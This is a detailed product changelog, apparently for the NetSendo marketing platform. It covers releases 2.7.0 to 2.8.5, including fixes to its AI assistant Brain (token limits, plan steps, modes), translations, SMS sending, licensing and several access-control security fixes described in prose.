- Covered by `tests/Feature/TelegramWebhookSecurityTest.php`. Translations: en, pl, de, es.

## [2.8.5] – The Brain API respects API key permissions - 2026-11-09

**Release date:** 2026-11-09

### Security

- **The Brain API now respects API key permissions.** `/api/v1/brain/*` accepted any valid API key, whatever permissions it was given: a key limited to, say, `subscribers:read` could read Brain's settings, with the Telegram bot token and the Perplexity and SerpAPI keys in plain text, and change settings, the knowledge base and plans. Brain now has its own permissions, `brain:read` and `brain:write` (Settings → API Keys). Reported privately by [realtasty](https://github.com/realtasty).
  - Existing keys with full access get both permissions automatically, so their integrations keep working. A narrower key loses Brain access until you add the Brain permissions to it.
  - Saved secrets no longer leave the server in JSON, not in the API and not in the panel page. Instead, `secret_hints` gives the last four characters of each. Testing the Perplexity or SerpAPI connection without typing a key now tests the saved one on the server.
  - The queued CSV export of a list (`POST /api/v1/lists/{list}/export`) now needs `subscribers:read`, like the inline export.

## [2.8.4] – Brain's token limit is per task, not per day - 2026-11-09

**Release date:** 2026-11-09

### Changed

- **Brain's token limit belongs to one task, not to the whole day.** Brain stopped every task for the rest of the day once 100,000 tokens were used: about four campaigns on a large model, so an account with many lists and tasks stopped working by noon. The limit could not be changed anywhere in the panel, although the message said "increase the limit in settings". A task is now one chat message, the run of a plan, one goal step or one cron task, and each has its own budget. A task that goes over it makes no further AI call: the message or the plan report says how many tokens it used and where to change the limit, the next steps of the plan are marked as skipped, nothing is sent after them, and a goal step stopped this way is not retried. Other tasks keep working. A plan run inside a chat message counts towards that message.
  - Set the limit in *Brain → Settings → Token limit per task* (default 100,000; 0 = no limit). Today's usage is shown next to it and in the Monitor, as a statistic that blocks nothing. Telegram's `/status` shows both.
  - The API setting is `task_token_limit` (`PUT /brain/api/settings`); `daily_token_limit` is no longer used.

### Fixed

- The approval summary in the Monitor and on Telegram showed `****Steps to execute:****` with doubled bold markers.
- A dry run of an immediate send said the campaign would go out "at now" (in Polish "o teraz", in German "um jetzt", in Spanish "a las ahora"). It now says it would go out now, and a scheduled one says when it is scheduled for.

## [2.8.3] – Brain sends the message its plan made, goals from the chat keep going - 2026-11-09

**Release date:** 2026-11-09

Found in a second live review of Brain on a GOLD instance, in all three modes.

### Fixed

- **A Brain send could mail and rewire an older message.** Planners fill `message_id` of the send step with the number of the step that creates the message (`"message_id": 3`), and the send step read it as a database ID: it attached the plan's list to whichever older message had that ID, turned it into a broadcast and sent it. The same happened in dry-run mode, which also set that message back to draft. A send or A/B step now always uses the message created earlier in its own plan; a given ID is used only by plans that create no message, and a dry run changes nothing. The same applies to A/B test IDs, and starting a test or sending its winner no longer falls back to "the latest test".
- **A failed content step no longer leaves a placeholder to send.** When the content step failed (or the model answered without a body), the message step saved `<p>Message content</p>` and the send step would have mailed it. The message step now fails without content, a send step does not run after any failed step of its plan, and a message with an empty body or that placeholder is never sent.
- **Failed steps count as failed.** A step that reported failure ("message not found", a send blocked by the safety checks) was stored as completed, and its plan as completed and successful although nothing was sent. Such a step is now failed and logged as an error, and a plan fails when a step that changes or sends something failed, or when every step failed. A failed read-only step does not fail a report whose other steps worked.
- **Goals from the chat.**
  - In advisory mode Brain opens no goals: a request with several steps gets advice like any other.
  - In semi-automatic and autonomous mode the first step starts at once: a plan to approve (the chat said "approve each step" with nothing to approve), or a run. When a step's plan finishes, the next step starts on the queue; this used to happen only with the hourly Brain cron enabled, while the chat said it had started. A failed step is retried once, and a step that failed twice waits for the user.
  - Progress counts the planned steps: a five-step goal was 100% complete, and closed, after its first plan. Step dependencies are compared as step numbers, and nothing new starts while a step of the goal waits for approval or runs (the chat, the queue and the cron each opened the same step).
  - Goals untouched for 30 days are no longer mentioned in answers.
- **The chat can approve its own plans.** A plan card in the chat had no buttons, because the plan never reached the page, and after approving in the Monitor the chat never learned the result. Plans now belong to their conversation: the chat shows *Approve* and *Reject* (also after a reload), and the result of an approved plan is posted into the conversation.
- **A model without quota no longer stops Brain.** When the model assigned to a task fails (a free Gemini key has no quota for Gemini 2.5 Pro, a key was revoked), the call is retried once on the Brain model.
- **Fewer needless questions.** A campaign request that names the subject, the content or the list is planned instead of being answered with the full questionnaire and every list of the account. When questions are needed, the lists are shown only if the request named none (at most 15).
- A question about your own offer ("what plans do we have and what does the cheapest cost?") is answered in the conversation from the knowledge base instead of going to the research agent, unless it asks for a web search.
- Mode names instead of keys: the plan card in the chat and Telegram's `/mode` and `/status` showed `brain.mode.semi_auto_label`. The *Web research* row of the advanced model settings showed `brain.task.research`, and the Monitor showed raw event names such as `plan_execution_finished`.
- The *Plans today* tile in the Monitor showed all-time completed and failed counts under today's number.
- Brain reports compare the campaigns of the report's period: a report "for the last 30 days" named an August campaign the best of the period. Opens in the trends step count each subscriber once, like the campaign statistics next to them.
- Advice, questions and plan cards in the chat record the tokens they used.
- The campaign plan report was in English in every language ("Completed steps"), and a suggested task said "Zbadaj 1 firm".
- **The `latest` Docker image comes from the newest commit of main.** A merge and the release commit right after it were built in parallel, and whichever build finished last published `:latest`. On 2026-11-08 the merge commit's image, which still said 2.8.1, finished last, so installations updated to `latest` showed 2.8.1 although they ran the 2.8.2 code. A newer build of main now cancels the older one.

## [2.8.2] – Brain understands chat commands, the mode you see is the mode it works in - 2026-11-08

**Release date:** 2026-11-08

### Changed

- **A global Brain mode applies to every agent.** Choosing Manual, Semi-automatic or Autonomous in *Brain → Settings* (or `/mode` in Telegram) now clears the per-agent modes, and saving the agent modes stores only the agents that differ from the global mode. Saving the agent modes used to store a mode for every agent, freezing the global mode of that moment, so after a later switch the agents kept the old one: on a reviewed instance every agent stayed autonomous while the chat header said semi-automatic. The chat header, the Monitor and the dashboard widget show the mode the agents really work in, or *Mixed*. An agent set to *Advisory* now only advises, also when the global mode is semi-automatic (it used to get plans to approve). See *Upgrading* for the migration.
- **Every Brain service uses the model chosen for Brain:** the model assigned to the task in *Advanced model settings*, else the Brain model (*Settings → AI model*), else the first usable integration. Goal detection and decomposition, situation analysis, the weekly digest, playbooks, the campaign calendar, campaign lessons, style extraction and agents without an assigned task used whichever integration came first in the database. *Orchestration (intent classification)* and *General conversation* in the advanced settings were never read; they now choose the model for intent classification and for chat answers.
- Plans made from the chat no longer count towards whichever goal happens to be active; only plans made for a goal do.

### Fixed

- **Brain understands chat commands again.** Intent classification (is a message a question or a task, and for which agent) ran on the first AI integration in the database, not on the model chosen for Brain, and on the reviewed instance it never succeeded. Brain then fell back to keyword matching that sent the agent the word `keyword_match` instead of the request: a question about returns went to the CRM agent ("CRM Agent could not create a plan for: keyword_match"), and a request for a campaign to a test list in manual mode came back as a guide about hot leads taken from an old goal. Classification now uses the *Orchestration* model (or the Brain model) and also reads JSON wrapped in a sentence. When it fails, questions stay in the conversation and an agent is chosen only for a command naming its area. Agents always get the user's own words next to the classified intent, and active goals reach the prompts as background, not as the topic. The revenue, funnel and deliverability agents could never be chosen from the chat, because the classifier listed only the first seven agents. A web-chat message is classified once, not twice. Covered by `BrainReviewFixesTest`.
- **OpenAI GPT-5 and o-series models work.** The OpenAI provider always sent `max_tokens` and a temperature, and reasoning models reject both. They now get `max_completion_tokens` with room for their hidden reasoning (at least 4,096) and the default temperature. A token limit is sent only when one is set: the old default of 65,536 was more than gpt-4o allows.
- **Gemini 2.5 no longer answers short tasks with nothing.** Thinking counts against `maxOutputTokens`, so a small limit left no room for the answer. Flash models now skip thinking for answers of up to 4,096 tokens; the other thinking models get 8,192 tokens of room on top of the limit. Thinking tokens are counted in the token usage.
- **Monitor.**
  - A plan left "executing" kept the "Brain is working…" bar on for good: one had been at step 2 of 4 since March. A run with no progress for 2 hours is no longer shown as current work, and the hourly `brain:close-stale-plans` marks it failed. The same command fails approved plans that were never run within a day, and cancels drafts and waiting plans older than 7 days that have no open approval. Nothing is deleted.
  - *Last activity* showed 96 days while Brain had answered minutes before, because the chat did not update the stored time.
  - A request the agent could not plan counted as a success (100% for the CRM agent).
  - The plan counters disagreed: 7 active on the tile, 0 in the list.
  - The activity list showed raw event names and statuses (`brain_start`, `cron_task`). It now shows translated names and, for a failed scheduled task, its reason, which is now stored.
  - Suggested tasks were in English in every language.
- Research that found nothing is no longer saved to the knowledge base. Entries such as "the research data is empty" came back in every prompt.
- A request handled by an agent from the web chat left an empty "Untitled" conversation in the list, because the stream attempt opened one and the fallback opened another. Conversations without messages are not listed.
- The dashboard open and click rates count each recipient of a message once and never exceed 100%. A live instance showed 114.3%.

### Upgrading (Docker)

- `docker compose pull && docker compose up -d`. One migration normalises the per-agent Brain modes: where the global mode is Manual they are cleared (in the chat they had no effect there), elsewhere the entries equal to the global mode are dropped. Check *Brain → Settings → Agent modes* after the update.
- Knowledge base entries saved earlier from failed research stay. Delete them in *Brain → Settings → Knowledge base* if you have any.

## [2.8.1] – Brain answers again after a day over its token limit - 2026-11-08

**Release date:** 2026-11-08

### Fixed

- **Brain answers again the day after its token limit was reached.** The daily token counter was reset only when tokens were charged, but over the limit no AI call was made, so nothing was charged and the count from the last active day stayed: the chat (web and Telegram) kept answering "Daily AI token limit reached. Try again tomorrow" for good, even with no tokens used that day, and there is no field in the panel to raise the limit. A count from an earlier day no longer counts (`AiBrainSettings::tokensUsedToday()`), and the Telegram `/status` and the Monitor show today's count. Covered by `BrainTokenLimitTest`.

### Upgrading (Docker)

- `docker compose pull && docker compose up -d`. No configuration file changes and no migrations since 2.8.0.

## [2.8.0] – Translated messages and validation, buyers reach the thank-you page, GOLD for contributors - 2026-11-08

**Release date:** 2026-11-08

### Added

- **GOLD for contributors.** Merged contributions earn points, and points earn a free NetSendo GOLD licence: 12 months for the first point, 12 more months for the second, no end date from the third. Maintainers label a merged pull request `reward` (1 point) or `reward-large` (3 points); a confirmed vulnerability reported through SECURITY.md counts as 3 points. The rules, what counts and how to claim the licence are in CONTRIBUTING.md; contributions merged before the programme count too. A claim emailed to contact@netsendo.com is answered within minutes with a one-time code that the author posts as a comment to confirm the GitHub account, then the key; further points extend the licence automatically.
- A pull request template with the checklist from CONTRIBUTING and the author's confirmation that they understand the change and license it to NetSendo.
- **Reply detection explains Gmail.** When the mailbox is a Gmail mailbox, or the reply inbox host or user is on gmail.com, the "Reply detection" section shows the settings Gmail needs (`imap.gmail.com`, port 993, SSL, the full address as the user) and says that Gmail accepts an app password there, not the Google account password. On a Gmail mailbox it also says that connecting Gmail with Google (OAuth) covers sending only. A "Fill in Gmail settings" button enters the host, port and encryption, and the connected Gmail address when the user field is empty.
- The `Contributor reward` workflow comments on a merged pull request with a `reward` or `reward-large` label: it confirms the points and tells the author how to claim the licence. It runs on `pull_request_target` without checking out the pull request's code.
- **DKIM selector for a domain** (*Deliverability Shield → domain*). Amazon SES (Easy DKIM) and some other relays sign with per-domain token selectors that cannot be guessed; enter one of them (or paste the whole `token._domainkey.example.com` name from the provider's console) and the check looks it up first. The card also shows which selectors were tried or which one was found.
- `PUT`/`PATCH /api/v1/ab-tests/{id}` changes a draft A/B test (name, test type, winning metric, sample share, duration, auto-select and confidence threshold, validated as on creation). A running or finished test answers 409. The route was registered and documented before, but there was no method behind it, so every call ended in a 500.

### Changed

- **EULA §5.7 "Complimentary GOLD Licence"** (new), with the definitions "Complimentary GOLD Licence" and "Contributor Programme" and matching wording in the definition of "GOLD Licence", §4.2, §5.3 and §18.2: NetSendo may grant GOLD free of charge, for a period or without an end date. Such a licence covers one installation of the official software, is personal and has no cash value, is a thank-you and not payment for a contribution (§8.5 applies either way), comes without the GOLD support of §12.3 unless the grant says otherwise, and ends on a breach of the EULA or a misrepresentation. Later changes to the programme do not affect licences already granted.
- **Times in messages follow the order the message form describes: Message > List > Group > User Account.** A queue message's *Pick a time* was read in UTC unless *Send in subscriber's timezone* was ticked, and a scheduled broadcast's date in the message's or the account's timezone, never the list's or group's, although the Timezone field says "Default (according to list/group/account settings)" and the CRON (send in subscriber's timezone) and the API's schedule endpoint already used that order. Both now use the same rule (`Message::resolveTimezone()`; with several lists the one with the lowest ID decides), and the edit form shows a scheduled date in the timezone it was entered in. See *Upgrading* for what changes on existing installations.
- **The DMARC generator starts with `p=none`** (monitoring, nothing blocked) and offers `quarantine` and then `reject` as the next steps, starting one step after the policy the domain already publishes. Its records use relaxed alignment (the DMARC default) and no `ruf`; strict `adkim=s; aspf=s` failed mail sent from subdomains or through relays that sign with a parent domain. An existing `rua` address is kept.
- **The SPF generator keeps the current record** and only adds the includes the domain's sending providers need. It used to replace the record with the provider includes (dropping other senders such as the mail host or a CRM, and the IP addresses it meant to keep), and for SMTP mailboxes it proposed `include:_spf.<NetSendo host> -all`, an include that does not exist for SMTP sending. SMTP relays are now recognised by their host (Amazon SES, SendGrid, Google Workspace, Microsoft 365, Mailgun); for an unknown SMTP server with no SPF record the generator asks for the provider's include instead of guessing one.
- Texts of the panel that were Polish in every language are translated (en, pl, de, es): message save and queue messages, list messages, SMS provider names and credential labels, the form builder's style and redirect settings, the "no mailbox" errors on the queue screen (in the account owner's language) and the prefix of copied messages, forms and automations (`[COPY]` in English, `[KOPIA]` in Polish; over the API, which runs in the app locale, copies are now named `[COPY] …` by default).

### Fixed

- **Validation and login errors follow the panel language** ([#74](https://github.com/NetSendo/NetSendo/issues/74)). Laravel ships these texts in English only, so a Polish, German or Spanish user saw "The name field is required.", "These credentials do not match our records." or "We have emailed your password reset link." `lang/{pl,de,es}/` now has `validation.php` (every rule of Laravel 13, with names for common fields such as `email`, `first_name` or `subject`), `passwords.php` and `pagination.php`, and `auth.php` has `failed` and `throttle`. The API keeps answering in English. Covered by `ValidationTranslationsTest`.
- **Success and error messages show text instead of raw keys** ([#72](https://github.com/NetSendo/NetSendo/issues/72)). About 140 messages returned by the backend were keys such as `polar.settings_saved`, `nmi.ip_added` or `calendar.connected`, because their language files did not exist. Added in en, pl, de and es: `ab_tests`, `brands`, `calendar`, `campaign_auditor`, `cron`, `logs`, `names`, `nmi`, `polar`, `settings` (WooCommerce), `sms_lists`, `stripe`, `template_builder` and `tpay`, plus the insert save messages and the CRM texts that were missing everywhere: the emails about a contact's reply, a won, lost or moved deal and an overdue task, the activity entries for a sent email and a completed task, the company lookup errors and the Card Intel settings message. `BackendTranslationKeysTest` checks that every literal key used in `app/` has a text in all four languages (German and Spanish may still fall back to English).
- **Default lead scoring rules have names** ([#67](https://github.com/NetSendo/NetSendo/issues/67)). Every new account got its 14 default rules (*CRM → Settings → Lead Scoring*) named and described with raw keys such as `crm.scoring.defaults.email_opened.name`, because `crm.php` had no `scoring.defaults` section in any language. The texts are added in en, pl, de and es, new rules are written in the account owner's language, and a migration renames stored rules that still carry a raw key (in the owner's language, English when none is set). Rules a user renamed keep their name. Covered by `LeadScoringDefaultRulesTest`.
- **Buyers reach the thank-you page after paying in a sales funnel** ([#66](https://github.com/NetSendo/NetSendo/issues/66)). Stripe, Polar and Tpay send the buyer back to `/checkout/success/{funnel}`, but the checkout route `/checkout/{type}/{product}` was registered first and took that address, so the buyer saw a 404 and the funnel's thank-you URL or page was never used. The checkout route now accepts only `stripe`, `polar` and `tpay`. The default thank-you page showed raw keys such as `sales_funnels.thank_you_heading`, and saving a funnel answered `sales_funnels.created`: `lang/{pl,en,de,es}/sales_funnels.php` did not exist and is added. Covered by `SalesFunnelThankYouPageTest`.
- **A licence key can be entered while a licence is active.** The licence page showed the key field only when there was no licence, so with SILVER on there was nowhere to paste a GOLD key from an email (bought on netsendo.com or granted free of charge). The licence card now has *Already have a GOLD key, e.g. from an email? Enter it here* (*Have a new licence key?* with GOLD); the key is checked with the licence server before it replaces the current one.
- **Upgrade to GOLD no longer stays locked after the order tab was closed.** For 72 hours after a purchase was started, every visit to the licence page waited for the payment for up to 15 minutes with the button disabled. The button now always opens the order again, the wait can be cancelled (*Cancel purchase*, `POST /license/cancel-gold`), and a started purchase ends as soon as GOLD is on by any route (a key entered, a key sent to the installation, a store purchase). Covered by tests in `GoldPurchaseTest`.
- **The public activation endpoint `POST /api/license/webhook` no longer replaces an active GOLD licence with a lower plan.** Any valid SILVER key posted there switched a GOLD installation to SILVER; such a request now answers 409. The endpoint also stores the installation's address with the key, like the other activation routes. The netsendo.com admin panel uses it to hand a GOLD key granted there to the installation, so the licence switches without pasting anything.
- **A GOLD licence that loses its end date on the licence server no longer ends locally on the old date.** The daily `license:verify` copied a new expiry date from the server but kept the old one when the server answered GOLD without a date, so a GOLD granted for 12 months and later changed to no end date (same key) would have turned into SILVER on the old date. An answer whose `expires_at` is null now removes the local date; an answer without the field still leaves it alone. Covered by two tests in `GoldPurchaseTest`.
- **Deliverability Shield badges never turned green.** The dashboard and the domain page compared the SPF, DKIM and DMARC statuses with `pass`, a value the check never stores (it stores `valid`, `warning`, `critical` or `pending`), so every badge stayed red and the overall pill grey. Warnings are now amber and checks still to run grey. The status texts of the domain page showed raw keys such as `deliverability.spf.valid`, and three groups of the lang file (`domain`, `score`, `folder`) were overwritten by plain strings of the same name further down, so their texts were never found either; the dashboard's stats and the simulation history showed raw keys too.
- **The published DMARC policy was never stored**, so a domain with `p=reject` was shown, scored and advised as `p=none`. The daily DMARC upgrade check read the wrong status value and history fields and never got past its first condition.
- DKIM records published without the optional `v=DKIM1` tag (Amazon SES, many hosting panels) were not recognised, and an SMTP mailbox was looked up only under the selectors `default`, `mail` and `dkim`. The common selectors of Microsoft 365, Google, Mailchimp and SendGrid are tried as well.
- **The mailbox chosen when creating a list was ignored**: only the edit page saved it as the list's default mailbox. Choosing "none" on the edit page did not clear it either. The create page showed the raw key `mailing_lists.mailbox_defaults_label`. Both pages now accept only a mailbox of the account; sending loads the list's default mailbox by its ID alone, so before this an ID of another account's mailbox could be saved.
- **Webhooks with a URL longer than 255 characters ended in a 500** on MySQL: the API accepts 2,048 characters, the column was `VARCHAR(255)` (now `VARCHAR(2048)`). Switching a webhook back on, also one NetSendo switched off after 10 failed deliveries, resets its failure count, so the next failure does not switch it off again.
- `DOCKER_INSTALL.md`: the database backup commands ran `mysqldump` with a terminal (`docker compose exec` without `-T`), which writes the password warning into the dump and turns its line endings into CRLF, used the database name `netsendo` instead of `DB_DATABASE` (`netsendo_prod`) and gave `docker compose cp` the container name instead of the service; the steps that rebuilt the frontend with `npm run build` cannot run in the image, and the advice to change `REVERB_PORT` to 8086 stopped broadcasting. `README.md` said `install.sh` starts on port 8080; it uses 5029.
- **Reverb** (Live Visitors) can be kept off the public interface and moved to another host port without breaking broadcasting: `REVERB_BIND_ADDRESS` (default `0.0.0.0`, as before) and `REVERB_HOST_PORT` (default `REVERB_PORT`, as before) in `docker-compose.yml`. `install.sh` gives every new installation a random `REVERB_APP_KEY` and `REVERB_APP_SECRET` instead of the example values, which are public and sign access to the private channels.

### Upgrading (Docker)

- `docker compose pull && docker compose up -d`. Three migrations: `domain_configurations.dkim_selector` (new, nullable), `webhooks.url` widened to 2,048 characters, and the default lead scoring rules that still carry a raw key as their name or description get the text in the owner's language.
- **Send times of queue messages with *Pick a time*:** for subscribers who sign up after the update, the hour is read in the message's timezone (Message > List > Group > User Account) instead of UTC. With an account in Europe/Warsaw and no list or message timezone, 09:00 now means 09:00 Warsaw time, one hour earlier (two in summer) than before. Entries already planned keep their time. If you had set the hour in UTC on purpose, set it again in your timezone or give the message the timezone UTC.
- **Scheduled broadcasts** of a list or group with its own timezone go out at the entered time in that timezone. Broadcasts already scheduled keep their stored time; when you open and save one, its date is read in the new timezone.
- **Reverb, optional:** take the new `docker-compose.yml` to use `REVERB_BIND_ADDRESS` and `REVERB_HOST_PORT`. Installations from 2.7.2 or older still use the example `REVERB_APP_KEY` and `REVERB_APP_SECRET`: replace both in `.env` with random values (`openssl rand -hex 16`) and run `docker compose up -d`. Behind a reverse proxy that forwards `/app/` to Reverb, also set `REVERB_BIND_ADDRESS=127.0.0.1`. Nothing changes for an installation that keeps its files.

### Tests

- `DeliverabilityShieldTest`, `ListDefaultMailboxTest`, `MessageTimezoneTest`, `PanelTranslationsTest`, `SalesFunnelThankYouPageTest`, `LeadScoringDefaultRulesTest`, `BackendTranslationKeysTest`, `ValidationTranslationsTest`, `Api/AbTestUpdateApiTest` and three new cases in `Api/WebhookApiTest` (full suite: 729 passed). The 255-character limit of `webhooks.url` cannot be seen on SQLite; the migration was checked on MySQL 8.4 (a 332-character URL failed with error 1406 before it and was stored whole after it).

## [2.7.2] – SMS campaigns send again, the WordPress plugin subscribes, accounts stay apart - 2026-11-08

**Release date:** 2026-11-08

### Fixed

- **SMS campaigns from the panel were never sent.** "Send now" stored the campaign with status `sent`, but the SMS cron only processes `scheduled` campaigns, so nothing went out. "Schedule" wrote the chosen date to `send_at`, while the cron reads `scheduled_at`, so a scheduled SMS went out at the next cron run instead of at the chosen time. Queue (autoresponder) SMS saved as active stayed `sent` and never ran either. The panel now stores SMS campaigns like email ones: `scheduled` with `scheduled_at` set to now, or to the chosen time entered in the user's timezone and stored in UTC; queue SMS are `scheduled` and active. The edit form shows a scheduled time in the user's timezone.
- **"Send test SMS" always failed.** The panel called the SMS providers with a parameter they do not have (`message:` instead of `content:`), so PHP threw an error that the `catch (\Exception)` block did not catch. A test SMS the provider rejects is now reported with the provider's error instead of "Test SMS sent".
- **The send_sms MCP tool and `POST /api/v1/sms/send`.** The MCP client sends the text as `content`, the endpoint required `message`, so every call from an AI assistant ended in 422. The endpoint now accepts both names, a `subscriber_id` alone is enough (the SMS goes to the subscriber's number), a subscriber of another account answers 404, and a number no contact has answers 422 instead of 500 (a contact without an email address cannot be created). The MCP client now sends `message`.
- **The WordPress plugin (1.1.2) could not add anyone to a list.** It sent the list as `list_id`, the API requires `contact_list_id`, so every signup and every content-gate unlock ended in "Subscription failed". Its "subscribers only" gates never recognised a subscriber either: the check read the single subscriber the API returns as if it were a list. Both are fixed; *Marketplace → WordPress → Download Plugin* serves 1.1.2, and installed plugins are offered the update.

### Security

- **The fallback mailbox and SMS provider could belong to another user of the instance.** When the default mailbox (or SMS provider) could not be used, NetSendo looked for any other active one under its daily limit with `whereRaw('daily_limit IS NULL OR sent_today < daily_limit')`; without parentheses the `OR` escaped the user condition, so a campaign could go out through another user's mailbox or SMS account. The condition is now grouped.
- **`POST /api/v1/subscribers` accepted tag IDs of another account** and returned them with the contact. Tags must now belong to the API key's account (as lists already had to).
- **`POST /api/webhooks/purchase` picked a contact with the given email from any account.** It now looks only in the API key's account.

### Tests

- `SmsCampaignSchedulingTest`, `Api/SmsSendApiTest`, `ProviderFallbackOwnerScopeTest` and `Api/ApiAccountScopeTest`.

### Upgrading (Docker)

- `docker compose pull && docker compose up -d`. No configuration file changes and no migrations since 2.7.1. SMS campaigns saved with status `sent` before this release are not re-sent: save them again (or click **Send** again) to queue them.

## [2.7.1] – Live Visitors connects to the configured Reverb address - 2026-11-08

**Release date:** 2026-11-08

### Fixed

- **Live Visitors connected every browser to `ws://localhost:8085` in Docker installs.** The page read `VITE_REVERB_HOST`, `VITE_REVERB_PORT` and `VITE_REVERB_SCHEME` with `env()` in its controller. The Docker entrypoint runs `php artisan config:cache`, and with a cached configuration `env()` returns nothing outside the config files, so the page ignored `.env` and fell back to `localhost`, `8085` and `http`: on any instance opened from another computer the real-time visitor list never connected. The values now live in `config/broadcasting.php` (`browser`) and reach the page through `config()`. After changing them, `docker compose up -d` applies them; no frontend rebuild is needed, and `npm run build` cannot run in the production container anyway. Checked in the 2.7.0 image with a cached configuration: the old code gave the browser `localhost`, the new one the `.env` address.
- **`MCP_API_KEY` from `.env` was never found** by the MCP status in the panel and by `php artisan mcp:test-connection` for the same reason, and the `services.mcp.api_key` setting they looked at first did not exist. It does now (`config/services.php`).
- `tests/Feature/RuntimeConfigTest.php` checks the Live Visitors page against the configured address and fails when app code, routes or views call `env()` directly.

### Upgrading (Docker)

- `docker compose pull && docker compose up -d`. No configuration file changes since 2.7.0.

## [2.7.0] – Semantic Brain knowledge base, rich-text blocks, one container migrates - 2026-11-08

**Release date:** 2026-11-08

### Upgrading (Docker)

- `docker compose pull && docker compose up -d` is enough to get 2.7.0: the image also guards `migrate` and `db:seed` with a database lock, so an install that keeps its current configuration files no longer runs the migrations in four containers at once.
- For the whole fix, also take the new `docker-compose.yml` and `docker/php/docker-entrypoint.sh` (in a git checkout: `git pull`; otherwise download them from `v2.7.0`, see *Updates* in README or DOCKER_INSTALL). The compose file mounts the installation's own copy of the entrypoint over the one in the image, so the image cannot replace it. With both files, only `app` migrates and seeds, and `scheduler`, `queue` and `reverb` start after it.
- No new container, port or `.env` setting is required. Three migrations add the semantic knowledge base (`knowledge_chunks`, two columns in `ai_brain_settings`, `knowledge_entries.content` as `MEDIUMTEXT`). Back up the database before updating, as with every release that migrates.

### Added

- **Semantic Brain knowledge base (GOLD).** Until now Brain put the five best-rated entries of a few fixed categories into every prompt, whatever the task was about, so in a large knowledge base most of what it knew never reached it. With GOLD every entry is split into chunks of about 1,200 characters, each chunk is turned into an embedding vector, and for every task Brain gets the chunks that match it: the user's message in the chat, the topic of an e-mail or campaign, a goal, a playbook brief or a cron task. The brand voice and company entries stay in writing tasks as before, and an entry can now have up to 100,000 characters (10,000 on SILVER).
  - **Embeddings** come from an AI integration the installation already has: OpenAI (`text-embedding-3-small` by default), Google Gemini (`gemini-embedding-001`), OpenRouter or a local Ollama model (`bge-m3`). Anthropic and Grok have no embedding endpoint. *Brain → Settings → Knowledge base → Semantic search* picks the integration and model (automatic by default), tries the model before saving it, shows how many entries are indexed and can re-index. A new model embeds the whole knowledge base again in the background; vectors of different models are never mixed.
  - **No new service.** MySQL Community cannot search vectors (the `VECTOR` type of MySQL 9 has no distance function outside HeatWave), so vectors are stored as packed float32 in the new `knowledge_chunks` table (768 dimensions where the model can shorten them) and compared in PHP, about 60 ms for 5,000 chunks. Words found by the existing full-text index, the task's categories and verified entries add a small bonus, and matches far weaker than the best one are left out.
  - **Kept in step:** an added or changed entry is embedded by a queued job (`IndexKnowledgeEntry`), changed text drops its old vectors on any plan, and `brain:index-knowledge` (hourly, GOLD only; `--sync`, `--user=`) embeds whatever is missing, e.g. entries saved while the provider was down or before GOLD. Saving an entry never fails because of the provider.
  - **Without GOLD**, without an embedding provider, or when the provider does not answer, Brain reads the knowledge base by category as before. Vectors made under GOLD are kept.
  - The knowledge base search of the API (`GET /api/v1/brain/knowledge?search=`) also searches by meaning with GOLD.
  - Code: `app/Services/Brain/Knowledge/{KnowledgeChunker,KnowledgeEmbedder,KnowledgeIndexer,SemanticKnowledgeSearch,EmbeddingTarget}.php`, `EmbeddingProviderInterface` for the OpenAI, Gemini, OpenRouter and Ollama providers, `SemanticKnowledgeController`, `Feature::SemanticKnowledge`; texts in en, pl, de, es. Covered by `tests/Feature/SemanticKnowledgeTest.php` and `tests/Unit/KnowledgeChunkerTest.php`.
### Changed

- **The text block in the email template builder is edited in a rich-text editor.** Its content field was a plain text box that showed the block without its HTML tags and saved any edit back as one plain paragraph, so changing one word of AI-generated or library content dropped its links, bold text, line breaks, paragraphs, headings and colours. It is now an editor (TipTap) with bold, italic, underline, link, bulleted and numbered lists, line break (also Shift+Enter), undo and redo, and an edit keeps the block's formatting and its inline styles exactly as written (`#64748b` stays hex, `mso-*` properties stay).
  - **Nothing is saved until you change the text.** Clicking into the editor, selecting and leaving it keep the block's HTML byte for byte, and undoing every change brings the original HTML back exactly.
  - **Insert variable** inserts at the cursor (replacing a selection) instead of at the end of the text; without a cursor in the editor, at the end. Variables go in as text, snippets and signatures as HTML, tables and images included.
  - **AI:** Generate, Improve and the AI assistant panel replace the block's content as before; the editor shows the new text with a fresh undo history. Improve receives the block's HTML with its formatting.
  - **Email-safe HTML.** The editor knows paragraphs, line breaks, bold, italic, underline, strikethrough, links, lists, headings, quotes, rules, styled `span` and `div`, images and tables. Anything else in a block (`script`, `iframe`, forms, `<font>`, CSS classes) is dropped the first time the block is edited. Links open in a new tab; `javascript:` addresses are refused, placeholders such as `[[unsubscribe]]` work as addresses, `netsendo.com` becomes `https://netsendo.com` and `jan@firma.pl` a `mailto:` link. List items and table cells are stored without an inner `<p>` (`<li>text</li>`), so email clients do not add paragraph margins inside lists and signatures. Pasted text keeps bold, links and lists but not the fonts and colours of where it came from.
  - Code: `Components/TemplateBuilder/TextBlockEditor.vue` (new) and `BlockEditor.vue`; toolbar texts in en, pl, de, es.

### Fixed

- **The quick install script (`install.sh`) starts a working installation.** It downloaded only `docker-compose.yml` and the nginx config, so Docker created folders in place of `docker/php/docker-entrypoint.sh` and `docker/php/uploads.ini` and the app container never started; its `.env` also had no `APP_KEY` (the containers mount `.env` read-only and cannot write one) and pointed the app at database port 33006. The script now downloads every file the compose file mounts, from the same release as the image (`VERSION=2.6.0` takes the `v2.6.0` files and the `2.6.0` image), builds `.env` from `.env.example` with a new `APP_KEY` and a random database password, refuses to overwrite an existing installation's `.env`, and waits until the app answers. Checked with a clean install in Docker: all containers up, `/` redirects to `/login`, no pending migrations.
- **The help menu no longer links to `forum.netsendo.com`**, which does not exist.
- **Web research entries reach Brain again.** Research saved entries under categories the AI made up (e.g. `marketing`, `marketing_strategy`); Brain reads the knowledge base by category, so it never used them, and the edit form refused them. They move to *Insights* (the old category is kept as a tag), and new entries with an unknown category are stored the same way.
- Adding a knowledge base entry without choosing a category failed silently: the form started with a category that does not exist. It starts with *Company* now.
- An Ollama integration behind a proxy now sends its optional API key as a bearer token; it was never sent.
